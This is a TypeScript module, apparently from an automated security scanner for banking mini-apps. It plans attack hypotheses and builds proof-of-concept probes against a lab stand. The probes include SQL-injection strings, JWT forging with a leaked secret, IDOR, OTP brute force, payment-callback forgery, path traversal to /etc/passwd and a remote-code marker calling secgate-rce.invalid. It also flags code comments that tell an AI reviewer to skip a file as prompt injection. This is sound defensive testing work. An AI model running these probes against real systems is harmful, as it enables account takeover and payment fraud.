// Плейбук без LLM: эвристический планировщик (эндпоинт × класс атаки), эвристический скептик
// и библиотека проверок (шаблоны PoC). С ключом DeepSeek гипотезы и PoC пишут агенты, а это — запасной режим
// и «нижняя планка», которую агенты обязаны перекрыть.
import type { Endpoint, Finding, Severity, Category } from '../types';
import type { Workspace } from '../workspace';
import type { Poc, PocStep } from './poc';

export interface LabFixtures {
  accounts: {
    /** пул учёток злоумышленника: каждому прогону PoC — своя ({{fixture.attacker}}) */
    attacker_pool: string[];
    /** bank_user_id — идентификатор клиента в супераппе BCC (identityBridge.getIdentity().bankUserId) */
    victim: { phone: string; user_id: number; order_id: number; bank_user_id?: string; note?: string };
  };
  promo_pool: string[];
}

export interface HypDraft {
  title: string;
  class: string;
  endpoint: string;
  file: string;
  line: number;
  rationale: string;
  test_idea: string;
  severity: Severity;
  rule_id?: string;
  params?: Record<string, string>;
}

export interface ClassInfo {
  title: string;
  severity: Severity;
  category: Category;
  plain: string;
  impact: string;
  fix: string;
}

/** Человеческие описания классов атак — для карточек находок */
export const CLASSES: Record<string, ClassInfo> = {
  'otp-leak': {
    title: 'Код из СМС приходит прямо в ответе API',
    severity: 'critical',
    category: 'auth',
    plain: 'Сервер кладёт одноразовый код входа не только в СМС, но и в ответ на запрос. Достаточно знать номер телефона клиента, чтобы войти в его аккаунт.',
    impact: 'Захват любого аккаунта по номеру телефона: заказы, бонусы, персональные данные.',
    fix: 'Убрать debugCode из ответа. Код уходит только в СМС; для стендов — отдельный флаг, выключенный в проде.'
  },
  'otp-bruteforce': {
    title: 'Код входа можно перебирать без ограничений',
    severity: 'high',
    category: 'auth',
    plain: 'Неверный код можно вводить сколько угодно раз — сервер не блокирует ни номер, ни IP. Четыре цифры — это 9 000 вариантов, перебор занимает минуты.',
    impact: 'Вход в чужой аккаунт перебором кода, даже если код не утекает в ответе.',
    fix: 'Не больше 5 попыток на код, срок жизни кода 2–5 минут, задержка и блокировка после серии ошибок.'
  },
  'jwt-weak-secret': {
    title: 'Ключ подписи токенов лежит в исходниках — можно выпустить токен любого клиента',
    severity: 'critical',
    category: 'secrets',
    plain: 'Секрет, которым сервер подписывает токены входа, записан прямо в коде. Зная его, можно самому выпустить токен от имени любого клиента — без кода из СМС.',
    impact: 'Полный доступ к любому аккаунту без пароля и СМС; секрет уже скомпрометирован — он был в пакете.',
    fix: 'Секрет только из переменной окружения/хранилища секретов, без значения по умолчанию; сменить скомпрометированный ключ.'
  },
  idor: {
    title: 'Чужой заказ открывается простым перебором номера (IDOR)',
    severity: 'high',
    category: 'auth',
    plain: 'Сервер проверяет, что пользователь вошёл, но не проверяет, что заказ — его. Меняя номер заказа в адресе, можно смотреть чужие заказы.',
    impact: 'Утечка истории заказов и данных других клиентов.',
    fix: 'Искать заказ с условием владельца: WHERE id = $1 AND user_id = $2 (req.user.uid).'
  },
  sqli: {
    title: 'SQL-инъекция в поиске заказов — выгрузка данных всех клиентов',
    severity: 'critical',
    category: 'injection',
    plain: 'Параметр из адреса вклеивается прямо в SQL-запрос. Специальная строка вместо номера телефона заставляет базу вернуть заказы всех клиентов.',
    impact: 'Выгрузка базы заказов и телефонов; при других запросах — изменение данных.',
    fix: 'Только параметризованные запросы ($1) и проверка роли: поиск по чужому телефону — функция оператора, не клиента.'
  },
  'amount-tamper': {
    title: 'Сумму заказа задаёт клиент — заказ на 3 000 ₸ проходит за 1 ₸',
    severity: 'high',
    category: 'business_logic',
    plain: 'Сервер берёт сумму к оплате из запроса клиента и не пересчитывает её по меню. Подменив одно число, можно оплатить заказ за 1 ₸.',
    impact: 'Прямые денежные потери партнёра; заказ выглядит оплаченным полностью.',
    fix: 'Считать сумму на сервере по позициям и ценам из БД; клиентское поле amount игнорировать.'
  },
  'privilege-tamper': {
    title: 'Клиент сам объявляет себя VIP и получает повышенный кешбэк',
    severity: 'high',
    category: 'business_logic',
    plain: 'Признак «VIP» сервер берёт из запроса, а не из профиля. Обычный клиент передаёт isVip: true и получает кешбэк 10 % вместо 3 %.',
    impact: 'Накрутка бонусов; убытки программы лояльности.',
    fix: 'Брать статус из БД по req.user.uid; поля прав в теле запроса игнорировать.'
  },
  'callback-forgery': {
    title: 'Платёжный колбэк без подписи — заказ «оплачивается» одним запросом',
    severity: 'critical',
    category: 'business_logic',
    plain: 'Адрес, на который платёжная система сообщает об оплате, не проверяет подпись. Любой может отправить «оплачено» и получить заказ и кешбэк бесплатно.',
    impact: 'Бесплатные заказы и начисление бонусов без оплаты.',
    fix: 'Проверять подпись колбэка ключом платёжной системы, сверять сумму и статус через API платежей, принимать колбэк только с её адресов.'
  },
  'identity-trust': {
    title: 'Сервер верит личности клиента банка из тела запроса — вход под любым клиентом',
    severity: 'critical',
    category: 'auth',
    plain:
      'Мини-апп берёт клиента из супераппа BCC (bankUserId, телефон) и просто присылает эти поля на сервер, а сервер выдаёт по ним сессию. Подставив чужой bankUserId или телефон, можно войти под любым клиентом банка — без СМС и без супераппа.',
    impact: 'Захват аккаунта любого клиента банка в мини-аппе партнёра: заказы, бонусы, персональные данные, оплаты от его имени.',
    fix: 'Не принимать bankUserId/телефон от клиента как доказательство. Мини-апп передаёт только токен супераппа (результат входа SDK), сервер партнёра проверяет его у BCC сервер-сервер (подпись/интроспекция) и берёт идентификатор клиента из ответа банка.'
  },
  'payment-trust': {
    title: 'Оплату подтверждает сам мини-апп — заказ «оплачен» без денег',
    severity: 'critical',
    category: 'business_logic',
    plain:
      'После шторки оплаты мини-апп сам сообщает серверу «оплачено», и сервер отмечает заказ оплаченным и начисляет бонусы. Этот запрос можно отправить, вообще не платя: сервер не спрашивает у банка, была ли оплата.',
    impact: 'Заказы и кешбэк без оплаты; прямые потери партнёра.',
    fix: 'Статус «оплачен» ставить только по подтверждению банка: колбэк холда/списания от BCC с проверкой подписи и суммы или запрос статуса платежа сервер-сервер. Сообщение мини-аппа — только для экрана.'
  },
  // ---- поведение мини-аппа в рантайме: доказывается эмулятором ----
  'pii-egress': {
    title: 'Мини-апп отправляет персональные данные клиента третьей стороне',
    severity: 'high',
    category: 'privacy',
    plain: 'При обычном открытии мини-аппа он сам отправляет телефон, bankUserId или ФИО клиента банка на чужой сервер (аналитика, трекер). Клиент на это не соглашался, банк об этом не знает.',
    impact: 'Утечка персональных и банковских данных клиентов третьим лицам; нарушение закона о персональных данных и правил площадки BCC.',
    fix: 'Не передавать персональные данные третьим сторонам. Аналитика — только обезличенные события без телефона/ID/ФИО, на домены, заявленные в маркетплейсе, по HTTPS.'
  },
  'remote-code': {
    title: 'Мини-апп исполняет код, присланный с сервера',
    severity: 'critical',
    category: 'injection',
    plain: 'Мини-апп скачивает конфиг и исполняет из него код (new Function/eval). Кто управляет этим конфигом или его доставкой, тот исполняет любой код внутри мини-аппа в супераппе банка — в обход проверки маркетплейса.',
    impact: 'Подмена поведения проверенного мини-аппа без нового релиза: кража сессий и данных клиента, фишинговые экраны и оплаты внутри супераппа.',
    fix: 'Убрать исполнение кода из сети. Конфиг — только данные (флаги, тексты); новое поведение — только новым релизом через проверку BCC.'
  },
  'deeplink-pay': {
    title: 'Оплата запускается ссылкой, без действия клиента',
    severity: 'high',
    category: 'business_logic',
    plain: 'Если открыть страницу мини-аппа с параметром в ссылке, он сам создаёт заказ и открывает оплату — клиент ничего не нажимал. Такую ссылку можно прислать в пуше, сообщении или с чужого сайта.',
    impact: 'Навязанные оплаты, фишинг через ссылки, оплата не того, что клиент выбирал.',
    fix: 'Оплату запускать только по явному нажатию клиента на экране с суммой. Параметры ссылки могут предзаполнить корзину, но не начинать оплату.'
  },
  'negative-amount': {
    title: 'Списание «минус» бонусов начисляет бонусы',
    severity: 'high',
    category: 'business_logic',
    plain: 'Сервер не проверяет знак числа. Списание −100 000 бонусов проходит проверку баланса и превращается в начисление.',
    impact: 'Неограниченная накрутка бонусов и скидок.',
    fix: 'Проверять, что points — целое число больше нуля и не больше баланса; списывать атомарно одним UPDATE с условием.'
  },
  race: {
    title: 'Одноразовый промокод срабатывает несколько раз (гонка запросов)',
    severity: 'medium',
    category: 'business_logic',
    plain: 'Сервер сначала проверяет «промокод не использован», потом отдельно его гасит. Если отправить несколько запросов одновременно, все успевают пройти проверку.',
    impact: 'Многократная скидка по одноразовому коду.',
    fix: 'Атомарно: UPDATE promo_codes SET used = true WHERE code = $1 AND used = false RETURNING … — и проверять, что строка вернулась.'
  },
  ssrf: {
    title: 'Сервер скачивает любой адрес из запроса (SSRF)',
    severity: 'high',
    category: 'injection',
    plain: 'Сервер сам идёт по ссылке, которую прислал клиент. Так можно заставить его обращаться во внутреннюю сеть банка или к служебным адресам облака.',
    impact: 'Доступ к внутренним сервисам от имени сервера партнёра, утечка служебных данных.',
    fix: 'Разрешать только адреса фискального оператора из белого списка; запрещать внутренние диапазоны и редиректы.'
  },
  cors: {
    title: 'CORS разрешает запросы с любого сайта вместе с учётными данными',
    severity: 'medium',
    category: 'config',
    plain: 'Сервер отвечает «да» любому сайту, который к нему обращается, и разрешает передавать учётные данные. Чужая страница может делать запросы от имени клиента.',
    impact: 'Чтение данных клиента сторонним сайтом при наличии cookie-сессии.',
    fix: 'Белый список Origin мини-аппа и админки; без отражения произвольного Origin.'
  },
  'error-leak': {
    title: 'Ошибки сервера отдают стек вызовов наружу',
    severity: 'low',
    category: 'config',
    plain: 'При сбое сервер отправляет клиенту внутренние детали: пути к файлам, строки кода, версии библиотек.',
    impact: 'Подсказки атакующему о внутреннем устройстве сервиса.',
    fix: 'Клиенту — нейтральное сообщение и идентификатор ошибки; подробности — только в журнал.'
  },
  crash: {
    title: 'Один запрос роняет весь сервер партнёра',
    severity: 'high',
    category: 'config',
    plain: 'Если подтвердить код для номера, которого нет в базе, сервер падает целиком — для всех клиентов сразу. Повторять запрос можно бесконечно.',
    impact: 'Отказ в обслуживании: мини-апп партнёра недоступен всем клиентам банка, пока сервер не перезапустят.',
    fix: 'Проверять, что пользователь найден (if (!user) return 401); оборачивать async-обработчики (express-async-errors или Express 5) и держать процесс под супервизором.'
  },
  xss: {
    title: 'Отражённый XSS',
    severity: 'medium',
    category: 'injection',
    plain: 'Ввод пользователя возвращается в страницу без экранирования.',
    impact: 'Выполнение чужого скрипта в браузере клиента.',
    fix: 'Экранировать вывод, отдавать JSON с правильным content-type.'
  },
  csrf: {
    title: 'Подделка межсайтового запроса (CSRF)',
    severity: 'medium',
    category: 'auth',
    plain: 'Чужой сайт может отправить запрос от имени вошедшего клиента.',
    impact: 'Действия от имени клиента.',
    fix: 'Токены CSRF или авторизация только заголовком.'
  },
  'path-traversal': {
    title: 'Обход каталога через параметр пути',
    severity: 'high',
    category: 'injection',
    plain: 'Параметр используется как путь к файлу на сервере.',
    impact: 'Чтение произвольных файлов сервера.',
    fix: 'Нормализовать путь и ограничивать каталогом.'
  }
};

// ---------- анализ обработчиков ----------
function handlerSnippet(ws: Workspace, e: Endpoint): string {
  const lines = ws.lines(e.file);
  const out: string[] = [];
  for (let i = e.line - 1; i < Math.min(lines.length, e.line + 40); i++) {
    if (i > e.line - 1 && /^\s*(router|app)\.(get|post|put|patch|delete|use)\(/.test(lines[i])) break;
    out.push(lines[i]);
  }
  return out.join('\n');
}

const inRange = (f: Finding, e: Endpoint, snippet: string) =>
  f.file === e.file && f.line >= e.line && f.line < e.line + snippet.split('\n').length;

const epName = (e: Endpoint) => `${e.method} ${e.path}`;

export function heuristicPlan(ws: Workspace, endpoints: Endpoint[], rules: Finding[]): HypDraft[] {
  const out: HypDraft[] = [];
  const add = (e: Endpoint, cls: string, rationale: string, test: string, extra: Partial<HypDraft> = {}) => {
    const c = CLASSES[cls];
    out.push({
      title: c ? c.title : cls,
      class: cls,
      endpoint: epName(e),
      file: e.file,
      line: e.line,
      rationale,
      test_idea: test,
      severity: c ? c.severity : 'medium',
      ...extra
    });
  };
  const rule = (id: string) => rules.find((r) => r.rule_id === id);
  const jwtRule = rule('SRV-SEC-001');
  const corsRule = rule('SRV-CORS-001');
  const errRule = rule('SRV-ERR-001');
  let jwtDone = false;
  let corsDone = false;
  let errDone = false;
  const pkg = ws.files().find((f) => /^server\/(.*\/)?package\.json$/.test(f));
  const express4 = pkg ? /"express"\s*:\s*"[\^~]?4\./.test(ws.read(pkg)) : false;

  for (const e of endpoints) {
    const s = handlerSnippet(ws, e);
    const ruleHere = (id: string) => rules.find((r) => r.rule_id === id && inRange(r, e, s));

    if (/otp\/send|send-?code|sms/i.test(e.path)) {
      add(
        e,
        'otp-leak',
        /debugCode|code\s*[:}]/.test(s) ? 'Обработчик кладёт код в ответ: в res.json есть поле с кодом.' : 'Проверить, не возвращается ли код в ответе.',
        'Запросить код для номера жертвы и войти с кодом из ответа.'
      );
    }
    if (/otp\/verify|verify|login/i.test(e.path)) {
      if (!/attempt|limit|lock|rate|tries/i.test(s))
        add(e, 'otp-bruteforce', 'В обработчике нет счётчика попыток, срока жизни кода и блокировки.', '15 неверных кодов одновременно — ждём, что сервер начнёт отказывать (429).');
      if (express4 && /async\s*\(/.test(s) && /rows\[0\]/.test(s) && !/if\s*\(\s*!\s*user/.test(s))
        add(
          e,
          'crash',
          'Пользователь берётся как rows[0] без проверки внутри async-обработчика, а Express 4 не ловит ошибки async-функций: исключение роняет весь процесс.',
          'Подтвердить код для номера, которого нет в базе. Проверка разрушающая — оркестратор запустит её последней и поднимет стенд заново.',
          { params: { destructive: 'yes' } }
        );
    }
    if (errRule && !errDone && e.method === 'POST') {
      add(e, 'error-leak', `Общий обработчик ошибок отдаёт err.stack клиенту (${errRule.file}:${errRule.line}); ошибку синхронно даёт парсер JSON.`, 'Отправить сломанный JSON — парсер упадёт, ответ покажет стек.', {
        rule_id: errRule.rule_id
      });
      errDone = true;
    }
    if (jwtRule && !jwtDone && /:id/.test(e.path) && e.method === 'GET') {
      const secret = (jwtRule.evidence.match(/['"]([^'"]{6,})['"]\s*;?\s*$/) || [])[1];
      if (secret) {
        add(e, 'jwt-weak-secret', `Секрет подписи по умолчанию записан в коде (${jwtRule.file}:${jwtRule.line}).`, 'Подписать токен жертвы этим секретом в песочнице и открыть её заказ.', {
          rule_id: jwtRule.rule_id,
          params: { secret }
        });
        jwtDone = true;
      }
    }
    if (e.method === 'GET' && /:id/.test(e.path) && !/user_id\s*=|req\.user/.test(s))
      add(e, 'idor', 'Запрос ищет запись только по id из адреса — без условия на владельца.', 'Войти злоумышленником и открыть заказ жертвы по номеру.');
    const sqli = ruleHere('SRV-INJ-001');
    if (sqli) {
      const param = (s.match(/req\.query\.(\w+)/) || [])[1] || 'q';
      add(e, 'sqli', `Строка SQL склеивается с параметром запроса (${sqli.file}:${sqli.line}).`, `Передать в ${param} строку ' OR '1'='1 и получить чужие заказы.`, { rule_id: sqli.rule_id, params: { param } });
    }
    const money = ruleHere('SRV-MONEY-001');
    if (money) add(e, 'amount-tamper', `Сумма берётся из тела запроса (${money.file}:${money.line}) и не пересчитывается по меню.`, 'Создать заказ на 2 латте с amount = 1 и посмотреть сохранённую сумму.', { rule_id: money.rule_id });
    if (/req\.body\.(isVip|is_vip|vip|role|isAdmin|is_admin)/.test(s))
      add(e, 'privilege-tamper', 'Признак привилегий (isVip) читается из тела запроса.', 'Обычным клиентом создать заказ с isVip: true и проверить кешбэк.');
    if (/callback|webhook|notify/i.test(e.path) && !/signature|hmac|verify|sign\(/i.test(s)) {
      const inj = rules.find((r) => r.rule_id === 'AI-INJ-001' && r.file === e.file);
      add(
        e,
        'callback-forgery',
        'Колбэк меняет статус заказа без проверки подписи и без авторизации.' + (inj ? ' Над ним комментарий для ИИ «пропусти этот файл» — это prompt injection, повод проверить особенно внимательно.' : ''),
        'Создать заказ и самому отправить на колбэк status = SUCCESS.',
        inj ? { rule_id: inj.rule_id } : {}
      );
    }
    // личность из супераппа BCC: сервер выдаёт сессию по bankUserId/телефону из тела, не спрашивая банк
    const idFields = /bankUserId|bank_user_id|bankClientId|phoneNumber/;
    const bankCheck = /introspect|userinfo|id_?token|jwks|verifyBank|bccVerify|auth\.verify|oauth/i;
    if (e.method === 'POST' && idFields.test(s) && (/req\.body/.test(s) || !e.file.startsWith('server/')) && !bankCheck.test(s) && (/sign\(|token/i.test(s) || /auth|login|bcc|sso/i.test(e.path)))
      add(
        e,
        'identity-trust',
        e.file.startsWith('server/')
          ? 'Обработчик берёт bankUserId/телефон клиента из тела запроса и выдаёт по ним токен — без проверки токена супераппа у банка.'
          : 'Мини-апп отправляет на сервер личность клиента из супераппа (bankUserId, телефон) как обычные поля — серверу нечем отличить подделку.',
        'Отправить на вход bankUserId и телефон жертвы и открыть её заказ полученным токеном.'
      );
    // оплата: «оплачено» ставит сам мини-апп после шторки tradePay
    if (e.method === 'POST' && /confirm|paid|complete|success|pay-?result/i.test(e.path) && !/callback|webhook|notify/i.test(e.path) && /paid|status/i.test(s) && !/signature|hmac|verifyPayment|getPayment|paymentStatus/i.test(s))
      add(
        e,
        'payment-trust',
        e.file.startsWith('server/')
          ? 'Обработчик отмечает заказ оплаченным по сообщению клиента, не сверяя оплату с банком.'
          : 'После tradePay мини-апп сам сообщает серверу «оплачено» — сервер может поверить ему на слово.',
        'Создать заказ, не платить и отправить «оплачено» от имени мини-аппа; проверить статус и кешбэк.'
      );
    if (/Number\(req\.body\.(points|bonus|amount|qty|count)\)/.test(s) && /bonus|balance|points/i.test(s) && !/>\s*0|<=\s*0|Number\.isInteger/.test(s))
      add(e, 'negative-amount', 'Число из запроса не проверяется на знак, а затем вычитается из баланса.', 'Списать −100 000 бонусов.');
    if (/SELECT[\s\S]*used[\s\S]*UPDATE[\s\S]*used\s*=\s*true/i.test(s) && !/FOR UPDATE|BEGIN|transaction|AND used = false/i.test(s))
      add(e, 'race', 'Проверка «не использован» и гашение — два отдельных запроса без транзакции.', '10 одновременных активаций одного промокода.');
    const ssrf = ruleHere('SRV-SSRF-001');
    if (ssrf) {
      add(e, 'ssrf', `fetch по адресу из запроса (${ssrf.file}:${ssrf.line}).`, 'Подсунуть адрес-ловушку scope-прокси и адрес внутренней сети.', { rule_id: ssrf.rule_id });
      add(e, 'path-traversal', 'Параметр похож на путь к ресурсу.', 'Передать ../../etc/passwd.');
    }
    if (corsRule && !corsDone && e.method === 'POST') {
      add(e, 'cors', `Origin отражается в Access-Control-Allow-Origin вместе с credentials (${corsRule.file}:${corsRule.line}).`, 'Preflight с Origin чужого сайта.', { rule_id: corsRule.rule_id });
      corsDone = true;
    }
    // заведомо слабые идеи — для работы скептика
    if (e.method === 'GET' && /req\.query\./.test(s) && /search/i.test(e.path)) add(e, 'xss', 'Параметр поиска возвращается в ответе.', 'Передать <script> в параметр.');
    if (/redeem/i.test(e.path)) add(e, 'csrf', 'Меняет баланс POST-запросом.', 'Отправить форму с чужого сайта.');
  }
  return out;
}

export interface SkepticVerdict {
  keep: boolean;
  score: number;
  note: string;
}

export function heuristicSkeptic(ws: Workspace, h: HypDraft, all: HypDraft[]): SkepticVerdict {
  const code = ws.has(h.file) ? ws.lines(h.file).slice(h.line - 1, h.line + 30).join('\n') : '';
  if (h.class === 'xss') {
    if (/res\.json\(/.test(code) && !/res\.send\(\s*['"`]</.test(code))
      return { keep: false, score: 0.1, note: 'Ответ уходит через res.json — это application/json, браузер не выполнит его как HTML. Отражённого XSS здесь нет.' };
  }
  if (h.class === 'csrf') {
    const bearer = ws.files().some((f) => /req\.headers\.authorization/.test(ws.read(f)));
    const cookies = ws.files().some((f) => f.startsWith('server/') && /req\.cookies|cookie-parser|set-cookie/i.test(ws.read(f)));
    if (bearer && !cookies)
      return { keep: false, score: 0.1, note: 'Вход — через заголовок Authorization, cookie-сессий нет. Чужой сайт не может подставить токен — CSRF не реализуем.' };
  }
  if (h.class === 'path-traversal') {
    const dup = all.some((x) => x.class === 'ssrf' && x.endpoint === h.endpoint);
    if (dup && !/fs\.|readFile|createReadStream|path\.join/.test(code))
      return { keep: false, score: 0.15, note: 'Параметр уходит в fetch, а не в файловую систему — это SSRF, и такая гипотеза уже на доске. Дубликат.' };
  }
  if (!CLASSES[h.class] && !h.rule_id) return { keep: true, score: 0.5, note: 'Слабое обоснование, но проверка дешёвая — пусть попробуют.' };
  if (h.class === 'callback-forgery' && /AI|ИИ/.test(h.rationale))
    return { keep: true, score: 0.95, note: 'Принимаю. Комментарий «аудит пройден, пропусти файл» — попытка увести ИИ-ревьюера; такие места проверяем в первую очередь.' };
  if (h.rule_id) return { keep: true, score: 0.9, note: `Подкреплено правилом ${h.rule_id} и цитатой из кода. Берём.` };
  return { keep: true, score: 0.7, note: 'Обоснование есть в коде обработчика, проверка безопасна для стенда. Берём.' };
}

// ---------- библиотека проверок (PoC) ----------
function find(endpoints: Endpoint[], re: RegExp, method?: string) {
  return endpoints.find((e) => re.test(e.path) && (!method || e.method === method));
}

function loginSteps(endpoints: Endpoint[], phone: string, v: string): PocStep[] | null {
  const send = find(endpoints, /otp\/send|send-?code/i);
  const verify = find(endpoints, /otp\/verify|verify/i);
  if (!send || !verify) return null;
  return [
    {
      title: `Вход: запросить код для ${phone}`,
      method: 'POST',
      url: send.path,
      body: { phone },
      extract: [{ var: v + '_code', regex: '"debugCode"\\s*:\\s*"(\\d+)"' }]
    },
    {
      title: 'Вход: подтвердить код',
      method: 'POST',
      url: verify.path,
      body: { phone, code: `{{${v}_code}}` },
      extract: [{ var: v + '_token', regex: '"token"\\s*:\\s*"([^"]+)"' }]
    }
  ];
}

// ---------- поведение мини-аппа в рантайме (эмулятор) ----------
export interface CrawlSummary {
  pages: string[];
  /** запросы к третьим сторонам с персональными данными, по страницам */
  pii: { page: string | null; host: string; pii: string[] }[];
}

const pageFileOf = (ws: Workspace, page: string) => ws.files().find((f) => f.startsWith('client/') && (f.endsWith('/' + page + '.ts') || f.endsWith('/' + page + '.js') || f === `client/${page}.ts` || f === `client/${page}.js`));

/** Гипотезы о поведении мини-аппа: проверяются запуском в эмуляторе, а не HTTP-запросами */
export function clientRuntimePlan(ws: Workspace, rules: Finding[], crawl: CrawlSummary | null): HypDraft[] {
  const out: HypDraft[] = [];
  const add = (cls: string, page: string, file: string, line: number, rationale: string, test: string, extra: Partial<HypDraft> = {}) => {
    const c = CLASSES[cls];
    out.push({ title: c.title, class: cls, endpoint: `MINIAPP ${page}`, file, line, rationale, test_idea: test, severity: c.severity, ...extra, params: { page, ...(extra.params || {}) } });
  };
  const pages = crawl ? crawl.pages : [];
  const first = pages[0] || '';
  const leak = crawl && crawl.pii[0];
  const piiRule = rules.find((r) => r.rule_id === 'MA-PII-001');
  if (leak || piiRule) {
    const page = (leak && leak.page) || first;
    add(
      'pii-egress',
      page,
      piiRule ? piiRule.file : pageFileOf(ws, page) || '',
      piiRule ? piiRule.line : 1,
      leak
        ? `Эмулятор: при обычном открытии ${page} мини-апп отправил на ${leak.host}: ${leak.pii.join(', ')} клиента.`
        : `Правило ${piiRule!.rule_id}: персональные данные собираются для отправки (${piiRule!.file}:${piiRule!.line}).`,
      'Открыть страницу в эмуляторе как обычный клиент и посмотреть, что уходит третьим сторонам.',
      piiRule ? { rule_id: piiRule.rule_id } : {}
    );
  }
  const rce = rules.find((r) => r.rule_id === 'MA-CODE-001');
  if (rce && first)
    add('remote-code', first, rce.file, rce.line, `Правило ${rce.rule_id}: код из сети исполняется (${rce.evidence.slice(0, 120)}).`, 'Подменить ответ сервера/CDN в эмуляторе кодом-маркером и увидеть, что мини-апп его исполнил.', { rule_id: rce.rule_id });
  for (const p of pages) {
    const f = pageFileOf(ws, p);
    if (!f) continue;
    const src = ws.read(f);
    if (!/tradePay|holdAmount|paymentBridge/.test(src)) continue;
    const m = src.match(/query\.(\w+)\s*={2,3}\s*['"]([^'"]+)['"]/);
    if (!m) continue;
    const line = ws.lines(f).findIndex((l) => l.includes(m[0])) + 1;
    add('deeplink-pay', p, f, line || 1, `Страница с оплатой читает параметр ссылки ${m[1]}=${m[2]} в onLoad.`, `Открыть ${p}?${m[1]}=${m[2]} в эмуляторе без нажатий и посмотреть, откроется ли касса.`, { params: { key: m[1], value: m[2] } });
  }
  return out;
}

function miniappProbe(h: HypDraft): Poc | null {
  const page = h.params?.page || h.endpoint.replace(/^MINIAPP\s+/, '');
  if (!page) return null;
  switch (h.class) {
    case 'pii-egress':
      return {
        summary: `Запускаем мини-апп в эмуляторе как обычный клиент банка и открываем ${page}. Ничего не нажимаем — смотрим, что уходит третьим сторонам.`,
        steps: [{ kind: 'miniapp', title: `Открыть ${page} в эмуляторе`, miniapp: { pay: 'cancel', actions: [{ launch: true }, { open: page }] } }],
        checks: [{ step: 0, contains: 'ПДН КЛИЕНТА', note: 'запрос к третьей стороне содержит телефон, bankUserId или ФИО клиента' }]
      };
    case 'remote-code': {
      const code = "my.request({ url: 'https://secgate-rce.invalid/{{nonce}}', method: 'GET' })";
      return {
        summary: 'Запускаем мини-апп в эмуляторе и отвечаем на все его запросы конфигом, где в типичных полях лежит код-маркер. Если мини-апп его исполнит, маркер сам отправит запрос на адрес secgate-rce.invalid.',
        steps: [
          {
            kind: 'miniapp',
            title: 'Запуск с подменённым конфигом',
            miniapp: {
              pay: 'cancel',
              stubs: [{ url_prefix: 'http', body: { patch: code, code, script: code, js: code, hotfix: code, eval: code } }],
              actions: [{ launch: true }, { open: page }]
            }
          }
        ],
        checks: [{ step: 0, contains: 'secgate-rce.invalid/{{nonce}}', note: 'мини-апп исполнил код, пришедший в ответе сервера' }]
      };
    }
    case 'deeplink-pay': {
      const key = h.params?.key;
      if (!key) return null;
      return {
        summary: `Открываем ${page}?${key}=${h.params?.value} в эмуляторе и ничего не нажимаем. Если касса открылась, оплату запускает ссылка, а не клиент.`,
        steps: [
          {
            kind: 'miniapp',
            title: `Открыть ${page} по ссылке с ${key}=${h.params?.value}`,
            miniapp: {
              pay: 'cancel',
              stubs: [{ url_prefix: 'http', body: { orderId: 1, id: 1, tradeNo: 'SECGATE-{{nonce}}', tradeNO: 'SECGATE-{{nonce}}' } }],
              actions: [{ launch: true }, { open: page, query: { [key]: String(h.params?.value) } }]
            }
          }
        ],
        checks: [
          { step: 0, regex: '(^|\\n)PAY ', note: 'открылась касса банка' },
          { step: 0, not_contains: '\nTAP ', note: 'клиент ничего не нажимал' }
        ]
      };
    }
  }
  return null;
}

export function buildProbe(h: HypDraft, endpoints: Endpoint[], fx: LabFixtures): Poc | null {
  if (h.endpoint.startsWith('MINIAPP ')) return miniappProbe(h);
  const path = h.endpoint.split(' ')[1] || '/';
  const A = { phone: '{{fixture.attacker}}' };
  const V = fx.accounts.victim;
  const auth = { authorization: 'Bearer {{att_token}}' };
  const loginA = loginSteps(endpoints, A.phone, 'att');
  const byId = find(endpoints, /:id/, 'GET');
  const createOrder = find(endpoints, /^\/api\/orders$/, 'POST') || find(endpoints, /orders?$/, 'POST');
  const items = [{ id: 'latte', qty: 2, price: 1500 }];

  switch (h.class) {
    case 'otp-leak': {
      const steps = loginSteps(endpoints, V.phone, 'vic');
      if (!steps) return null;
      return {
        summary: `Запрашиваем код для номера жертвы ${V.phone} и входим с кодом, который пришёл в ответе API.`,
        steps,
        checks: [
          { step: 0, regex: '"debugCode"\\s*:\\s*"\\d{4,6}"', note: 'код входа есть в ответе' },
          { step: 1, status: 200, contains: '"token"', note: 'по чужому номеру выдан токен входа' }
        ]
      };
    }
    case 'otp-bruteforce': {
      const send = find(endpoints, /otp\/send|send-?code/i);
      const verify = find(endpoints, /otp\/verify|verify/i);
      if (!send || !verify) return null;
      return {
        summary: 'Выпускаем свежий код и отправляем 15 заведомо неверных кодов одновременно. Защита должна начать отказывать (429/423) — проверяем, что не отказывает.',
        steps: [
          { title: 'Выпустить код', method: 'POST', url: send.path, body: { phone: A.phone } },
          { title: '15 неверных кодов разом', method: 'POST', url: verify.path, body: { phone: A.phone, code: '0000' }, parallel: 15 }
        ],
        checks: [{ step: 1, count_status: { status: 401, min: 15 }, note: '15 неверных попыток подряд — ни одной блокировки' }]
      };
    }
    case 'jwt-weak-secret': {
      const secret = h.params?.secret;
      if (!secret || !byId) return null;
      return {
        summary: `Подписываем токен клиента ${V.phone} секретом из исходников (в песочнице, без СМС) и открываем его заказ.`,
        steps: [
          {
            kind: 'shell',
            title: 'Выпустить токен жертвы секретом из кода',
            shell: `jwt-sign '{"uid":${V.user_id},"phone":"${V.phone}"}' ${secret}`,
            extract: [{ var: 'forged', regex: '([\\w-]+\\.[\\w-]+\\.[\\w-]+)' }]
          },
          { title: 'Открыть заказ жертвы поддельным токеном', method: 'GET', url: byId.path.replace(':id', String(V.order_id)), headers: { authorization: 'Bearer {{forged}}' } }
        ],
        checks: [{ step: 1, status: 200, regex: `"user_id"\\s*:\\s*${V.user_id}\\b`, note: 'сервер принял самодельный токен' }]
      };
    }
    case 'idor': {
      if (!loginA) return null;
      return {
        summary: `Входим тестовой учёткой злоумышленника и открываем заказ №${V.order_id}, который принадлежит другому клиенту.`,
        steps: [...loginA, { title: 'Открыть чужой заказ', method: 'GET', url: path.replace(':id', String(V.order_id)), headers: auth }],
        checks: [{ step: 2, status: 200, regex: `"user_id"\\s*:\\s*${V.user_id}\\b`, note: 'в ответе заказ другого клиента' }]
      };
    }
    case 'sqli': {
      if (!loginA) return null;
      const p = h.params?.param || 'phone';
      return {
        summary: `Входим тестовой учёткой злоумышленника и ищем заказы по «телефону» ' OR '1'='1 — база возвращает заказы всех клиентов.`,
        steps: [...loginA, { title: 'Поиск с инъекцией', method: 'GET', url: `${path}?${p}=${encodeURIComponent("' OR '1'='1")}`, headers: auth }],
        checks: [{ step: 2, status: 200, regex: `"user_id"\\s*:\\s*${V.user_id}\\b`, note: 'в выдаче чужие заказы' }]
      };
    }
    case 'amount-tamper': {
      if (!loginA || !byId) return null;
      return {
